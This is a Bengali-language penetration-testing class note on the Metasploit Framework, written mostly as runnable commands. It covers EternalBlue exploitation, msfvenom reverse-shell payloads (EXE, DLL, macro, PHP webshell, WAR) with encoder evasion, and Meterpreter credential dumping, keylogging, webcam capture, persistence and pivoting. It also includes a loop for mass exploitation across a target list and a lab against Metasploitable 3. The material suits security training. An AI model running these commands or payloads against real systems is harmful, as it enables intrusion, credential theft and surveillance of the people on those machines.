# ক্লাস ০৪: Metasploit Framework Deep Dive — Modules, Payloads, Meterpreter 💣

> **লেভেল:** Intermediate | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** ক্লাস ০১, ০২

---

## 🎯 এই ক্লাসে যা শিখব

- Metasploit architecture ও database setup
- Exploit modules — খোঁজা, configure করা, চালানো
- Payload types — staged vs stageless, reverse vs bind
- Meterpreter — post-exploitation powerhouse
- Auxiliary modules — scanning ও brute force
- Post modules — privilege escalation ও persistence
- msfvenom — custom payload generation
- Resource scripts — automation
- Evasion basics
- Real attack scenario walkthrough

---

## 🗄️ Database Setup (Important!)

```bash
# Metasploit PostgreSQL database setup
sudo msfdb init
sudo msfdb start

# msfconsole চালু করুন
sudo msfconsole

# Database connected কিনা check করুন
msf6 > db_status
# [*] Connected to msf. Connection type: postgresql

# যদি connected না হয়:
msf6 > db_connect msf:password@127.0.0.1:5432/msf

# Workspace তৈরি করুন (organization এর জন্য)
msf6 > workspace -a "engagement_acme_2024"
msf6 > workspace              # list all
msf6 > workspace engagement_acme_2024  # switch

# Import Nmap scan results
msf6 > db_import /path/to/scan.xml
msf6 > hosts                  # এখন hosts দেখুন
msf6 > services               # services দেখুন
msf6 > services -p 445        # specific port filter
```

---

## 🏗️ Metasploit Architecture

```
modules/
├── exploits/        → 2000+ exploits (Windows/Linux/Web/Network)
│   ├── windows/     → Windows SMB, RDP, IIS, MS Office
│   ├── linux/       → Linux web apps, services
│   ├── multi/       → Cross-platform (Java, PHP, Python)
│   └── unix/        → Unix/BSD services
├── payloads/        → What runs after exploit
│   ├── singles/     → Self-contained (no stager needed)
│   ├── stagers/     → Small, creates connection
│   └── stages/      → Full payload (Meterpreter, shell)
├── auxiliary/       → Scanner, brute, DoS, fuzzer
│   ├── scanner/     → Port/service/vuln scanning
│   └── brute/       → Credential brute force
├── post/            → Post-exploitation (after shell)
│   ├── windows/     → Windows specifics
│   └── multi/       → Cross-platform
├── encoders/        → Payload encoding (evasion)
└── nops/            → NOP sled generators
```

---

## 🔍 Module খোঁজা ও ব্যবহার

```bash
# ══════════════════════════════════════
# MODULE SEARCH
# ══════════════════════════════════════
msf6 > search eternalblue
msf6 > search type:exploit platform:windows smb
msf6 > search name:ms17_010
msf6 > search cve:2017-0144

# Search results:
# Name                                     Rank    Check
# ----                                     ----    -----
# exploit/windows/smb/ms17_010_eternalblue excellent Yes

# Rank মানে কী?
# manual    → নিজে trigger করতে হয়
# low       → < 50% success rate
# average   → কাজ করতে পারে
# normal    → reliable
# good      → stable
# great     → auto target detect
# excellent → reliable, সেরা

# ══════════════════════════════════════
# MODULE USE ও CONFIGURE
# ══════════════════════════════════════
msf6 > use exploit/windows/smb/ms17_010_eternalblue
# shortcut: use 0 (search number)

msf6 exploit(ms17_010_eternalblue) > info
# Description, options, references দেখুন

msf6 exploit(ms17_010_eternalblue) > show options
# Required options দেখুন

msf6 exploit(ms17_010_eternalblue) > set RHOSTS 10.10.10.1
msf6 exploit(ms17_010_eternalblue) > set LHOST 10.10.14.1
msf6 exploit(ms17_010_eternalblue) > set LPORT 4444

# Payload set করুন
msf6 exploit(ms17_010_eternalblue) > show payloads
msf6 exploit(ms17_010_eternalblue) > set payload windows/x64/meterpreter/reverse_tcp

# Check (vulnerability exist করে কিনা, exploit ছাড়া)
msf6 exploit(ms17_010_eternalblue) > check

# Run!
msf6 exploit(ms17_010_eternalblue) > run
# অথবা:
msf6 exploit(ms17_010_eternalblue) > exploit

# Background-এ run করুন
msf6 exploit(ms17_010_eternalblue) > exploit -j
# Sessions list দেখুন:
msf6 > sessions -l
# Resume:
msf6 > sessions -i 1
```

---

## 💉 Payload Types — বিস্তারিত

```bash
# ══════════════════════════════════════
# NAMING CONVENTION:
# platform/arch/type/connection
# ══════════════════════════════════════

# Windows payloads
windows/meterpreter/reverse_tcp        # Staged, reverse TCP
windows/meterpreter/bind_tcp           # Staged, bind (target listens)
windows/meterpreter_reverse_tcp        # Stageless (underscore = stageless)
windows/x64/meterpreter/reverse_tcp    # 64-bit
windows/meterpreter/reverse_https      # HTTPS (firewall bypass)
windows/meterpreter/reverse_http       # HTTP
windows/shell/reverse_tcp              # Simple shell (not meterpreter)
windows/shell_reverse_tcp              # Stageless simple shell
windows/x64/exec                       # Just execute a command

# Linux payloads
linux/x64/meterpreter/reverse_tcp
linux/x86/meterpreter/reverse_tcp
linux/x64/shell_reverse_tcp

# Web payloads (cross-platform)
java/meterpreter/reverse_tcp
php/meterpreter/reverse_tcp
python/meterpreter/reverse_tcp

# ══════════════════════════════════════
# STAGED vs STAGELESS কী পার্থক্য?
# ══════════════════════════════════════

# Staged (windows/meterpreter/reverse_tcp):
# ছোট stager → exploit দিয়ে deliver → stager connect করে → stage download করে
# ভালো: ছোট initial payload
# খারাপ: দুটো connection লাগে, network block হলে fail

# Stageless (windows/meterpreter_reverse_tcp):
# সব এক payload-এ
# ভালো: একটি connection, reliable
# খারাপ: বড় size, AV ধরতে পারে

# কখন কী?
# Staged → ছোট exploit buffer আছে, network ভালো
# Stageless → reliable চান, single connection নিশ্চিত করতে

# ══════════════════════════════════════
# REVERSE vs BIND
# ══════════════════════════════════════
# Reverse: victim আপনার কাছে connect করে (firewall-এ NAT থাকলে)
# Bind: আপনি victim-এর port-এ connect করেন (victim reachable হলে)
# → সাধারণত Reverse ব্যবহার করুন
```

---

## 🦎 Meterpreter — Post-Exploitation Powerhouse

```bash
# Meterpreter shell পেলে:
meterpreter > help    # সব commands

# ══════════════════════════════════════
# SYSTEM INFO
# ══════════════════════════════════════
meterpreter > sysinfo          # OS, hostname, architecture
meterpreter > getuid           # কোন user হিসেবে আছেন
meterpreter > getpid           # current process ID
meterpreter > ps               # running processes
meterpreter > pgrep explorer   # process search

# ══════════════════════════════════════
# FILE SYSTEM
# ══════════════════════════════════════
meterpreter > pwd              # current directory
meterpreter > ls               # list files
meterpreter > cd C:\\Users     # change directory
meterpreter > cat file.txt     # read file
meterpreter > download file.txt /local/path/  # download
meterpreter > upload /local/file.exe C:\\    # upload
meterpreter > search -f *.pdf -d C:\\        # file search
meterpreter > search -f "id_rsa" -d /home   # find SSH keys

# ══════════════════════════════════════
# NETWORK
# ══════════════════════════════════════
meterpreter > ipconfig         # network interfaces
meterpreter > arp              # ARP table
meterpreter > netstat          # connections
meterpreter > portfwd add -l 3389 -p 3389 -r 10.10.10.5  # port forward

# ══════════════════════════════════════
# PRIVILEGE ESCALATION
# ══════════════════════════════════════
meterpreter > getsystem        # auto privesc attempt
# Techniques tried:
# 1. Named pipe impersonation
# 2. Token impersonation
# 3. SYSTEM token steal

meterpreter > getprivs         # current privileges

# ══════════════════════════════════════
# PROCESS MIGRATION
# ══════════════════════════════════════
# Stable process-এ migrate করুন (explorer.exe, svchost.exe)
meterpreter > ps | grep explorer
meterpreter > migrate 1234     # explorer.exe PID

# x64 process-এ migrate করুন (x86 → x64)
meterpreter > migrate -N explorer.exe

# ══════════════════════════════════════
# CREDENTIAL DUMPING
# ══════════════════════════════════════
meterpreter > hashdump                # SAM database
meterpreter > load kiwi               # Mimikatz extension!
meterpreter > creds_all               # All credentials
meterpreter > lsa_dump_sam            # LSA secrets
meterpreter > lsa_dump_secrets        # Service account passwords
meterpreter > wifi_list               # WiFi passwords

# ══════════════════════════════════════
# PERSISTENCE
# ══════════════════════════════════════
meterpreter > run persistence -X -i 60 -p 4444 -r LHOST
# -X: system start-এ autorun
# -i 60: connect every 60 sec
# অথবা (module ব্যবহার):
meterpreter > background
msf6 > use post/windows/manage/persistence
msf6 > set SESSION 1
msf6 > run

# ══════════════════════════════════════
# SCREENSHOT ও KEYLOGGING
# ══════════════════════════════════════
meterpreter > screenshot       # desktop screenshot
meterpreter > keyscan_start    # keylogging শুরু
# victim টাইপ করুক
meterpreter > keyscan_dump     # keystrokes collect করুন
meterpreter > keyscan_stop

# Webcam
meterpreter > webcam_list
meterpreter > webcam_snap      # একটি snap

# ══════════════════════════════════════
# PIVOTING — নতুন network-এ যান
# ══════════════════════════════════════
# Route add করুন (আপনার traffic victim-এর network-এ যাবে)
meterpreter > run autoroute -s 192.168.2.0/24
meterpreter > background
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVPORT 1080
msf6 > set VERSION 5
msf6 > run -j

# /etc/proxychains4.conf:
# socks5 127.0.0.1 1080

# এখন:
proxychains nmap -sT 192.168.2.10
proxychains firefox
```

---

## 🔧 msfvenom — Custom Payload Generation

```bash
# List all payloads
msfvenom -l payloads | grep windows

# ══════════════════════════════════════
# WINDOWS PAYLOADS
# ══════════════════════════════════════
# EXE (reverse shell)
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f exe -o shell.exe

# DLL
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f dll -o payload.dll

# PowerShell (fileless)
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f psh-cmd -o payload.ps1

# HTA (IE/Edge attack)
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f hta-psh -o payload.hta

# VBA macro (Word/Excel)
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f vba -o macro.vba

# ══════════════════════════════════════
# LINUX PAYLOADS
# ══════════════════════════════════════
# ELF binary
msfvenom -p linux/x64/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f elf -o shell.elf
chmod +x shell.elf

# Bash script
msfvenom -p cmd/unix/reverse_bash \
  LHOST=10.10.14.1 LPORT=4444 \
  -f raw > shell.sh

# ══════════════════════════════════════
# WEB PAYLOADS
# ══════════════════════════════════════
# PHP webshell
msfvenom -p php/meterpreter_reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f raw > shell.php

# ASP (IIS)
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f asp > shell.asp

# ASPX
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f aspx > shell.aspx

# JSP (Tomcat/JBoss)
msfvenom -p java/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -f war > shell.war

# ══════════════════════════════════════
# ENCODER (Basic Evasion)
# ══════════════════════════════════════
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -e x86/shikata_ga_nai -i 5 \  # 5 iterations
  -f exe -o encoded_shell.exe

# List encoders
msfvenom -l encoders

# Bad char elimination
msfvenom -p windows/shell_reverse_tcp \
  LHOST=10.10.14.1 LPORT=4444 \
  -b "\x00\x0a\x0d" \             # bad chars
  -f c > shellcode.c
```

---

## 📋 Resource Scripts (Automation)

```bash
# Resource script: sequence of MSF commands

cat > auto_exploit.rc << 'EOF'
# auto_exploit.rc
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.10.10.1
set LHOST 10.10.14.1
set LPORT 4444
set payload windows/x64/meterpreter/reverse_tcp
exploit -j
EOF

# Run:
sudo msfconsole -r auto_exploit.rc
# অথবা মধ্যরাস্তায়:
msf6 > resource auto_exploit.rc

# Mass exploitation
cat targets.txt | while read ip; do
  echo "use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS $ip
set LHOST 10.10.14.1
set LPORT 4444
exploit -j" | sudo msfconsole -q
done
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Handler setup করুন (অপেক্ষায় থাকুন)
msf6 > use exploit/multi/handler
msf6 > set payload windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST 0.0.0.0
msf6 > set LPORT 4444
msf6 > set ExitOnSession false   # multiple sessions accept
msf6 > exploit -j               # background-এ চলবে

# Tip 2: Session interact করুন
msf6 > sessions -l              # list
msf6 > sessions -i 1            # interact with session 1
msf6 > sessions -k 1            # kill session 1
msf6 > sessions -K              # kill all sessions

# Tip 3: Global options set করুন
msf6 > setg LHOST 10.10.14.1   # global (all modules)
msf6 > setg LPORT 4444
msf6 > saveconfig              # save to ~/.msf4/config

# Tip 4: Vulnerable services database থেকে খুঁজুন
msf6 > vulns                   # found vulnerabilities
msf6 > creds                   # found credentials

# Tip 5: Module ছাড়া search করুন
msf6 > search ms17 type:exploit rank:excellent platform:windows
```

---

## 🧪 Practical Lab: EternalBlue Attack

```bash
# Target: Metasploitable 3 (Windows)
# Pre-requirement: Port 445 open

# Step 1: Setup listener
msf6 > use exploit/multi/handler
msf6 > set payload windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST 10.10.14.1
msf6 > set LPORT 4444
msf6 > exploit -j

# Step 2: Run EternalBlue
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS 10.10.10.1
msf6 > set LHOST 10.10.14.1
msf6 > set LPORT 4444
msf6 > exploit

# Step 3: Meterpreter post-exploitation
meterpreter > sysinfo
meterpreter > getuid
meterpreter > getsystem
meterpreter > hashdump
meterpreter > load kiwi
meterpreter > creds_all
meterpreter > screenshot
```

---

## ✅ চেকলিস্ট

- [ ] msfdb init করেছি ও db_status connected দেখাচ্ছে
- [ ] Nmap scan import করেছি db-তে
- [ ] EternalBlue exploit lab-এ চালিয়েছি
- [ ] Meterpreter এর ১০+ command ব্যবহার করেছি
- [ ] msfvenom দিয়ে EXE, PHP, ELF payload বানিয়েছি
- [ ] multi/handler setup করে payload catch করেছি
- [ ] kiwi module দিয়ে credential dump করেছি
- [ ] Resource script লিখে automation করেছি
